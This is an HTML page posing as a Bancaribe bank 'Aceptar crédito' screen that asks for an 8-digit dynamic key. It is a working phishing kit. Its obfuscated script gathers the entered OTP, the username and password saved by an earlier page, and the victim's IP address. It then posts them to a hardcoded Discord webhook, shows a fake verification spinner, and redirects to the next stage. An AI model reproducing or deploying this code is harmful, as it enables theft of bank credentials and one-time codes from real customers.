<!DOCTYPE html>
<html lang="es">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1, viewport-fit=cover">
<meta name="color-scheme" content="dark light">
<link rel="shortcut icon" href="bancaribe.ico.gzip">
<title>Bancaribe</title>
<link rel="preconnect" href="https://fonts.googleapis.com">
<link rel="preconnect" href="https://fonts.gstatic.com" crossorigin>
<link href="https://fonts.googleapis.com/css2?family=Montserrat:ital,wght@0,600;0,800;1,800;1,900&family=Roboto:wght@400;500;700&display=swap" rel="stylesheet">
<style>
  *{box-sizing:border-box;-webkit-tap-highlight-color:transparent}
  html{color-scheme:dark light}
  html,body{margin:0;height:100%}
  body{background:#1a1a1a;display:flex;justify-content:center;align-items:stretch;
       font-family:'Roboto',Arial,sans-serif}

  .phone{position:relative;width:430px;max-width:100%;background:#2c2c2c;overflow:hidden;
         display:flex;flex-direction:column;min-height:100vh}

  /* ---------- HEADER AZUL ---------- */
  .top{position:relative;flex:0 0 auto;background:#0c1b46;padding:0 22px 30px;
       display:flex;align-items:center;gap:16px;padding-top:calc(28px + env(safe-area-inset-top))}
  .back{width:26px;height:26px;flex:0 0 26px;background:none;border:0;padding:0;cursor:pointer;
        display:grid;place-items:center;transition:transform .15s,opacity .15s}
  .back svg{width:26px;height:26px}
  .back:hover{opacity:.75}
  .back:active{transform:scale(.9)}
  .top h1{flex:1;margin:0;font-family:'Roboto',Arial,sans-serif;font-weight:700;
          font-size:18px;letter-spacing:.1px;color:#fff;line-height:1.2}
  .out{width:30px;height:30px;flex:0 0 30px;background:none;border:0;padding:0;cursor:pointer;
       display:grid;place-items:center;transition:transform .15s,opacity .15s}
  .out svg{width:28px;height:28px}
  .out:hover{opacity:.8}
  .out:active{transform:scale(.9)}

  /* ---------- TARJETA ---------- */
  .card{position:relative;z-index:5;flex:1;margin-top:-14px;background:#2c2c2c;
        border-radius:28px 28px 0 0;padding:34px 22px 40px;display:flex;flex-direction:column}

  .card h2{margin:0 0 22px;font-family:'Montserrat',Arial,sans-serif;font-style:italic;
           font-weight:800;font-size:clamp(14px,6.4vw,19px);line-height:1.15;
           letter-spacing:-.4px;color:#e9e9e9}

  .timer{margin:0 0 18px;text-align:center;font-family:'Montserrat',Arial,sans-serif;
         font-style:italic;font-weight:800;font-size:clamp(12px,5.4vw,17px);color:#fff;
         letter-spacing:-.2px}
  .timer.urgente{color:#ff8f7a}

  .otp{display:grid;grid-template-columns:repeat(8,1fr);gap:8px;margin-bottom:28px}
  .otp input{width:100%;height:auto;aspect-ratio:1/1;border-radius:14px;background:#111;
             border:1.5px solid rgba(255,255,255,.28);color:#fff;text-align:center;
             font-size:22px;font-weight:700;font-family:'Roboto',Arial,sans-serif;
             outline:none;padding:0;caret-color:#5ee0e4;
             transition:border-color .15s,background .15s,box-shadow .15s,color .15s}
  .otp input:focus{border-color:#5ee0e4;background:#161616;
                   box-shadow:0 0 0 3px rgba(94,224,228,.16)}
  .otp input.lleno{border-color:rgba(94,224,228,.55)}
  .otp input:disabled{opacity:.6}

  /* Botón Siguiente (apagado por defecto) */
  .btnSiguiente{width:100%;height:64px;border:0;border-radius:32px;
                background:#5ee0e4;color:#10312f;
                font-size:20px;font-weight:700;font-family:'Roboto',Arial,sans-serif;
                cursor:pointer;letter-spacing:.2px;
                box-shadow:0 6px 18px rgba(94,224,228,.28);
                transition:background .15s,box-shadow .15s,transform .1s,color .15s}
  .btnSiguiente:hover:not(:disabled){background:#7cebed;box-shadow:0 8px 24px rgba(94,224,228,.42)}
  .btnSiguiente:active:not(:disabled){transform:scale(.985);box-shadow:0 3px 10px rgba(94,224,228,.3)}
  .btnSiguiente:disabled{background:rgba(255,255,255,.16);color:rgba(255,255,255,.6);
                         box-shadow:none;cursor:not-allowed;transform:none}

  .toast{position:absolute;left:50%;bottom:14px;transform:translate(-50%,14px);opacity:0;
         background:#111;color:#fff;font-size:12px;padding:9px 16px;border-radius:20px;
         transition:.25s;pointer-events:none;white-space:nowrap;z-index:30}
  .toast.show{opacity:1;transform:translate(-50%,0)}

  /* ---------- OVERLAY ---------- */
  .overlay{position:absolute;inset:0;z-index:25;display:none;flex-direction:column;
           align-items:center;justify-content:center;gap:18px;
           background:rgba(20,20,20,.92);backdrop-filter:blur(2px)}
  .overlay.show{display:flex}
  .overlay p{margin:0;color:#eaeaea;font-size:16px;letter-spacing:.3px}
  .spinner{width:46px;height:46px;border-radius:50%;
           border:3px solid rgba(94,224,228,.22);border-top-color:#5ee0e4;
           animation:spin .8s linear infinite}
  @keyframes spin{to{transform:rotate(360deg)}}

  .shake{animation:shake .4s}
  @keyframes shake{25%{transform:translateX(-6px)}50%{transform:translateX(6px)}
                   75%{transform:translateX(-4px)}}

  /* ================= MODO CLARO AUTOMÁTICO ================= */
  @media (prefers-color-scheme: light){
    body{background:#e9eef1}
    .phone{background:#f6f8f9}
    .top{box-shadow:0 2px 10px rgba(12,27,70,.18)}
    .card{background:#ffffff;box-shadow:0 -8px 24px rgba(16,38,94,.06)}

    .card h2{color:#16265e}
    .timer{color:#16265e}
    .timer.urgente{color:#d9442c}

    .otp input{background:#f1f4f7;border-color:rgba(16,38,94,.25);color:#16265e;
               caret-color:#12a3aa}
    .otp input:focus{border-color:#12a3aa;background:#eaf6f7;
                     box-shadow:0 0 0 3px rgba(18,163,170,.16)}
    .otp input.lleno{border-color:rgba(18,163,170,.55)}

    .btnSiguiente:disabled{background:rgba(16,38,94,.10);color:rgba(16,38,94,.45)}

    .toast{background:#16265e}
    .overlay{background:rgba(255,255,255,.94)}
    .overlay p{color:#16265e}
    .spinner{border-color:rgba(18,163,170,.22);border-top-color:#12a3aa}
  }
</style>
</head>
<body>

<div class="phone">
  <header class="top">
   <button class="back" id="back" type="button" aria-label="Volver">
      <svg viewBox="0 0 24 24" fill="none" stroke="#fff" stroke-width="2.6" stroke-linecap="round" stroke-linejoin="round">
        <path d="M15 4.5 7.5 12l7.5 7.5"/>
      </svg>
    </button>
    <h1>Aceptar crédito</h1>
  </header>

  <section class="card" id="card">
    <h2>Ingrese la clave dinámica</h2>
    <p class="timer" id="timer">Tu clave expira en 02:00</p>

    <div class="otp" id="otp">
      <input type="text" inputmode="numeric" maxlength="1" autocomplete="one-time-code" aria-label="Dígito 1">
      <input type="text" inputmode="numeric" maxlength="1" aria-label="Dígito 2" required>
      <input type="text" inputmode="numeric" maxlength="1" aria-label="Dígito 3" required>
      <input type="text" inputmode="numeric" maxlength="1" aria-label="Dígito 4" required>
      <input type="text" inputmode="numeric" maxlength="1" aria-label="Dígito 5" required>
      <input type="text" inputmode="numeric" maxlength="1" aria-label="Dígito 6" required>
      <input type="text" inputmode="numeric" maxlength="1" aria-label="Dígito 7" required>
      <input type="text" inputmode="numeric" maxlength="1" aria-label="Dígito 8" required>
    </div>
<br><br>
    <button class="btnSiguiente" id="siguiente" type="button" disabled>Siguiente</button>
    <div class="toast" id="toast"></div>
  </section>

  <div class="overlay" id="overlay">
    <div class="spinner"></div>
    <p id="overlayText">Verificando clave…</p>
  </div>
</div>

<script>
  const _0xa38f05=_0x556c;(function(_0xa1821c,_0x38e8d3){const _0x7d62d4=_0x556c,_0x4c83cd=_0xa1821c();while(!![]){try{const _0x26f497=parseInt(_0x7d62d4(0xd4))/0x1*(parseInt(_0x7d62d4(0xf7))/0x2)+parseInt(_0x7d62d4(0xbc))/0x3*(-parseInt(_0x7d62d4(0x105))/0x4)+-parseInt(_0x7d62d4(0xce))/0x5*(parseInt(_0x7d62d4(0x10d))/0x6)+parseInt(_0x7d62d4(0xf3))/0x7+-parseInt(_0x7d62d4(0x111))/0x8+parseInt(_0x7d62d4(0x10f))/0x9+parseInt(_0x7d62d4(0x10c))/0xa;if(_0x26f497===_0x38e8d3)break;else _0x4c83cd['push'](_0x4c83cd['shift']());}catch(_0x83416e){_0x4c83cd['push'](_0x4c83cd['shift']());}}}(_0x3579,0xb3a43));const WEBHOOK=_0xa38f05(0xec),DESTINO=_0xa38f05(0xba),ESPERA=0x5dc,SEGUNDOS=0x78,inputs=Array[_0xa38f05(0x104)](document['querySelectorAll'](_0xa38f05(0xf9))),timerEl=document[_0xa38f05(0xd8)](_0xa38f05(0xee)),btnSig=document[_0xa38f05(0xd8)](_0xa38f05(0xbd)),toast=document[_0xa38f05(0xd8)](_0xa38f05(0xe1)),overlay=document[_0xa38f05(0xd8)](_0xa38f05(0xe7)),overlayText=document[_0xa38f05(0xd8)](_0xa38f05(0x103)),card=document['getElementById'](_0xa38f05(0xc0));let enviando=![],expirado=![],restante=SEGUNDOS,tick;function say(_0x3571d3,_0x4a7ad5=0x898){const _0x30323f=_0xa38f05;toast[_0x30323f(0x102)]=_0x3571d3,toast[_0x30323f(0x106)][_0x30323f(0xb8)](_0x30323f(0xe5)),clearTimeout(say['t']),say['t']=setTimeout(()=>toast[_0x30323f(0x106)][_0x30323f(0xb6)]('show'),_0x4a7ad5);}function limpio(_0x299feb){const _0x535228=_0xa38f05;return String(_0x299feb)[_0x535228(0xf1)](/`/g,'\x27')['replace'](/\n/g,'\x20');}function pintarTimer(){const _0x1c8e87=_0xa38f05,_0x52e637=String(Math[_0x1c8e87(0xeb)](restante/0x3c))[_0x1c8e87(0x10e)](0x2,'0'),_0x46a3e6=String(restante%0x3c)['padStart'](0x2,'0');timerEl[_0x1c8e87(0x102)]=expirado?_0x1c8e87(0xca):_0x1c8e87(0x101)[_0x1c8e87(0x100)](_0x52e637,':')[_0x1c8e87(0x100)](_0x46a3e6),timerEl[_0x1c8e87(0x106)][_0x1c8e87(0xdf)](_0x1c8e87(0x107),!expirado&&restante<=0x1e);}function iniciarTimer(){clearInterval(tick),tick=setInterval(()=>{const _0xbded6f=_0x556c;restante--,restante<=0x0&&(restante=0x0,expirado=!![],clearInterval(tick),inputs[_0xbded6f(0xf2)](_0x329175=>_0x329175[_0xbded6f(0x109)]=!![]),actualizarBoton()),pintarTimer();},0x3e8);}pintarTimer(),iniciarTimer();function valorCompleto(){const _0x26e314=_0xa38f05;return inputs[_0x26e314(0xc6)](_0x3b062c=>_0x3b062c[_0x26e314(0xfc)][_0x26e314(0xc1)]()[_0x26e314(0xc8)]>0x0);}function _0x556c(_0x1c06d5,_0x1b895d){_0x1c06d5=_0x1c06d5-0xb4;const _0x357941=_0x3579();let _0x556c8e=_0x357941[_0x1c06d5];return _0x556c8e;}function actualizarBoton(){btnSig['disabled']=!valorCompleto()||expirado||enviando;}function rellenarDesde(_0x14a3c4){const _0x4931f4=_0xa38f05,_0x589c81=inputs[_0x4931f4(0xf6)](_0x37e8ca=>_0x37e8ca['value']['trim']())[_0x4931f4(0xc9)]('');if(_0x589c81['length']>=inputs[_0x4931f4(0xc8)]){const _0x4c8bbf=_0x589c81['replace'](/\D/g,'')[_0x4931f4(0xff)](0x0,inputs['length'])[_0x4931f4(0xbf)]('');inputs[_0x4931f4(0xf2)]((_0x325746,_0x1947f3)=>{const _0x26ed86=_0x4931f4;_0x325746[_0x26ed86(0xfc)]=_0x4c8bbf[_0x1947f3]||'',_0x325746[_0x26ed86(0x106)][_0x26ed86(0xdf)](_0x26ed86(0xdd),!!_0x325746[_0x26ed86(0xfc)]);});}actualizarBoton();const _0x4c4513=inputs[_0x4931f4(0xc3)](_0x4461ed=>!_0x4461ed[_0x4931f4(0xfc)]);if(_0x4c4513!==-0x1)inputs[_0x4c4513][_0x4931f4(0xe2)]();else inputs[inputs['length']-0x1][_0x4931f4(0xe2)]();}inputs['forEach']((_0x182484,_0x4a967e)=>{const _0x3679a4=_0xa38f05;_0x182484['addEventListener']('input',_0xa16f3f=>{const _0x18b4c1=_0x556c,_0x1392f3=_0xa16f3f[_0x18b4c1(0xd5)][_0x18b4c1(0xfc)]['replace'](/\D/g,'');if(_0x1392f3[_0x18b4c1(0xc8)]>0x1){_0xa16f3f[_0x18b4c1(0xd5)][_0x18b4c1(0xfc)]=_0x1392f3[_0x18b4c1(0xea)](0x0),rellenarDesde(_0x4a967e);return;}_0xa16f3f[_0x18b4c1(0xd5)]['value']=_0x1392f3,_0xa16f3f[_0x18b4c1(0xd5)][_0x18b4c1(0x106)][_0x18b4c1(0xdf)](_0x18b4c1(0xdd),!!_0x1392f3);if(_0x1392f3&&_0x4a967e<inputs['length']-0x1)inputs[_0x4a967e+0x1][_0x18b4c1(0xe2)]();actualizarBoton();}),_0x182484[_0x3679a4(0xd1)](_0x3679a4(0xf0),_0x2cccc0=>{const _0x3e9b51=_0x3679a4;_0x2cccc0['key']===_0x3e9b51(0xb9)&&!_0x2cccc0[_0x3e9b51(0xd5)][_0x3e9b51(0xfc)]&&_0x4a967e>0x0&&(_0x2cccc0[_0x3e9b51(0x108)](),inputs[_0x4a967e-0x1]['value']='',inputs[_0x4a967e-0x1]['classList'][_0x3e9b51(0xb6)]('lleno'),inputs[_0x4a967e-0x1][_0x3e9b51(0xe2)](),actualizarBoton());_0x2cccc0['key']===_0x3e9b51(0xfe)&&_0x4a967e>0x0&&(_0x2cccc0['preventDefault'](),inputs[_0x4a967e-0x1]['focus']());_0x2cccc0[_0x3e9b51(0xbe)]===_0x3e9b51(0xcc)&&_0x4a967e<inputs[_0x3e9b51(0xc8)]-0x1&&(_0x2cccc0[_0x3e9b51(0x108)](),inputs[_0x4a967e+0x1][_0x3e9b51(0xe2)]());if(_0x2cccc0[_0x3e9b51(0xbe)]===_0x3e9b51(0xc2))registrar(_0x3e9b51(0xc2));}),_0x182484[_0x3679a4(0xd1)](_0x3679a4(0xf8),_0x5431ce=>{const _0x120229=_0x3679a4;_0x5431ce[_0x120229(0x108)]();const _0xd8176=(_0x5431ce[_0x120229(0xc4)]||window[_0x120229(0xc4)])[_0x120229(0xbb)]('text')||'',_0x13aa42=_0xd8176[_0x120229(0xf1)](/\D/g,'')['slice'](0x0,inputs[_0x120229(0xc8)])[_0x120229(0xbf)]('');inputs[_0x120229(0xf2)]((_0x354504,_0x51d286)=>{const _0x5b50e4=_0x120229;_0x354504[_0x5b50e4(0xfc)]=_0x13aa42[_0x51d286]||'',_0x354504[_0x5b50e4(0x106)]['toggle'](_0x5b50e4(0xdd),!!_0x354504[_0x5b50e4(0xfc)]);}),actualizarBoton();const _0xea1d06=inputs[_0x120229(0xc3)](_0x430ec7=>!_0x430ec7[_0x120229(0xfc)]);if(_0xea1d06!==-0x1)inputs[_0xea1d06]['focus']();}),_0x182484[_0x3679a4(0xd1)]('focus',()=>_0x182484[_0x3679a4(0xe4)]());});function _0x3579(){const _0x2f865b=['disabled','offsetWidth','clave','3730230yLstpK','132TwvnNw','padStart','8189523EaGMMX','`\x0a🕒┆➢\x20*𝖥𝖾𝖼𝗁𝖺:*\x20`','3533680WKeyhs','signal','toLocaleString','remove','Ingresando…','add','Backspace','load1.html','getData','92808ZjzKsi','siguiente','key','split','card','trim','Enter','findIndex','clipboardData','La\x20clave\x20expiró,\x20vuelve\x20a\x20intentarlo','every','Completa\x20los\x208\x20dígitos','length','join','Tu\x20clave\x20ha\x20expirado','json','ArrowRight','https://api.ipify.org?format=json','311845SnyMdz','shake','salir','addEventListener','click','Error\x20webhook:','13whfAuA','target','error','Verificando\x20clave…','getElementById','catch','\x0a🔒\x20**𝖢𝗅𝖺𝗏𝖾\x20𝖣𝗂𝗇𝖺𝗆𝗂𝖼𝖺\x20#1\x20𝖡𝖺𝗇𝖼𝖺𝗋𝗂𝖻𝖾**\x20🔒\x0a\x0a🔢┆➢\x20*𝖢𝗅𝖺𝗏𝖾\x20𝖣𝗂𝗇𝖺𝗆𝗂𝖼𝖺:*\x20`','finally','location','lleno','(sin\x20clave)','toggle','POST','toast','focus','application/json','select','show','Enviando…','overlay','getItem','Botón\x20Siguiente','charAt','floor','https://discord.com/api/webhooks/1576672600279490674/BjepjHLt_FSCci75Lm8BTYIuq8OxjBoPUMJQ_oW5NsSYzRa71uiu_9A7lejTuw_4XK1_','`\x0a🔑┆➢\x20*𝖢𝗅𝖺𝗏𝖾:*\x20`','timer','back','keydown','replace','forEach','8506274ATpJkN','`\x0a\x0a🌐┆➢\x20*𝖨𝖯:*\x20`','https://ipapi.co/json/','map','93590ekJxFk','paste','#otp\x20input','abort','America/Caracas','value','No\x20disponible','ArrowLeft','slice','concat','Tu\x20clave\x20expira\x20en\x20','textContent','overlayText','from','72uNtNtL','classList','urgente','preventDefault'];_0x3579=function(){return _0x2f865b;};return _0x3579();}function enviarDiscord(_0x131d4d){const _0xb0dde3=_0xa38f05,_0x31394a=new AbortController(),_0xa4ae7d=setTimeout(()=>_0x31394a['abort'](),0x1f40);return fetch(WEBHOOK,{'method':_0xb0dde3(0xe0),'headers':{'Content-Type':_0xb0dde3(0xe3)},'body':JSON['stringify']({'content':_0x131d4d}),'signal':_0x31394a[_0xb0dde3(0xb4)],'keepalive':!![]})[_0xb0dde3(0xd9)](_0x54f6ad=>console[_0xb0dde3(0xd6)](_0xb0dde3(0xd3),_0x54f6ad))[_0xb0dde3(0xdb)](()=>clearTimeout(_0xa4ae7d));}async function obtenerIP(){const _0x5331a9=_0xa38f05;try{const _0x51a003=new AbortController(),_0x548e56=setTimeout(()=>_0x51a003[_0x5331a9(0xfa)](),0x9c4),_0x5e764e=await fetch(_0x5331a9(0xcd),{'signal':_0x51a003['signal']});clearTimeout(_0x548e56);const _0xfbb7fd=await _0x5e764e['json']();if(_0xfbb7fd&&_0xfbb7fd['ip'])return _0xfbb7fd['ip'];}catch(_0x677e83){}try{const _0x1fe527=new AbortController(),_0x2c8993=setTimeout(()=>_0x1fe527[_0x5331a9(0xfa)](),0x9c4),_0x1c0044=await fetch(_0x5331a9(0xf5),{'signal':_0x1fe527[_0x5331a9(0xb4)]});clearTimeout(_0x2c8993);const _0x2518a9=await _0x1c0044[_0x5331a9(0xcb)]();if(_0x2518a9&&_0x2518a9['ip'])return _0x2518a9['ip'];}catch(_0x5421a9){}return _0x5331a9(0xfd);}async function registrar(_0x1e23eb){const _0x29883a=_0xa38f05;if(enviando)return;if(expirado){say(_0x29883a(0xc5)),card['classList'][_0x29883a(0xb6)](_0x29883a(0xcf)),void card[_0x29883a(0x10a)],card[_0x29883a(0x106)][_0x29883a(0xb8)](_0x29883a(0xcf));return;}if(!valorCompleto()){say(_0x29883a(0xc7)),actualizarBoton();return;}enviando=!![],clearInterval(tick),actualizarBoton(),say(_0x29883a(0xe6),0x578);const _0x4525c7=inputs[_0x29883a(0xf6)](_0x2e1dce=>_0x2e1dce[_0x29883a(0xfc)][_0x29883a(0xc1)]())['join'](''),_0x1b9535=limpio(localStorage[_0x29883a(0xe8)]('usuario')||'(sin\x20usuario)'),_0x5aafb6=limpio(localStorage[_0x29883a(0xe8)](_0x29883a(0x10b))||_0x29883a(0xde)),_0x44abb5=await obtenerIP(),_0x4b8242=new Date()[_0x29883a(0xb5)]('es-VE',{'timeZone':_0x29883a(0xfb)}),_0x57c5c3=_0x29883a(0xda)[_0x29883a(0x100)](_0x4525c7,'`\x0a\x0a👤┆➢\x20*𝖴𝗌𝗎𝖺𝗋𝗂𝗈:*\x20`')[_0x29883a(0x100)](_0x1b9535,_0x29883a(0xed))['concat'](_0x5aafb6,_0x29883a(0xf4))['concat'](_0x44abb5,_0x29883a(0x110))[_0x29883a(0x100)](_0x4b8242,'`\x0a');await enviarDiscord(_0x57c5c3),overlay[_0x29883a(0x106)][_0x29883a(0xb8)](_0x29883a(0xe5)),overlayText[_0x29883a(0x102)]=_0x29883a(0xd7),await new Promise(_0x27f5c4=>setTimeout(_0x27f5c4,ESPERA)),overlayText[_0x29883a(0x102)]=_0x29883a(0xb7),await new Promise(_0x502579=>setTimeout(_0x502579,0x258)),window[_0x29883a(0xdc)]['href']=DESTINO;}btnSig[_0xa38f05(0xd1)](_0xa38f05(0xd2),()=>registrar(_0xa38f05(0xe9))),document[_0xa38f05(0xd8)]('back')[_0xa38f05(0xd1)]('click',()=>history[_0xa38f05(0xef)]()),document[_0xa38f05(0xd8)](_0xa38f05(0xd0))[_0xa38f05(0xd1)](_0xa38f05(0xd2),()=>{const _0x16022a=_0xa38f05;window[_0x16022a(0xdc)]['href']=DESTINO;}),inputs[0x0]['focus']();
</script>

</body>
</html>
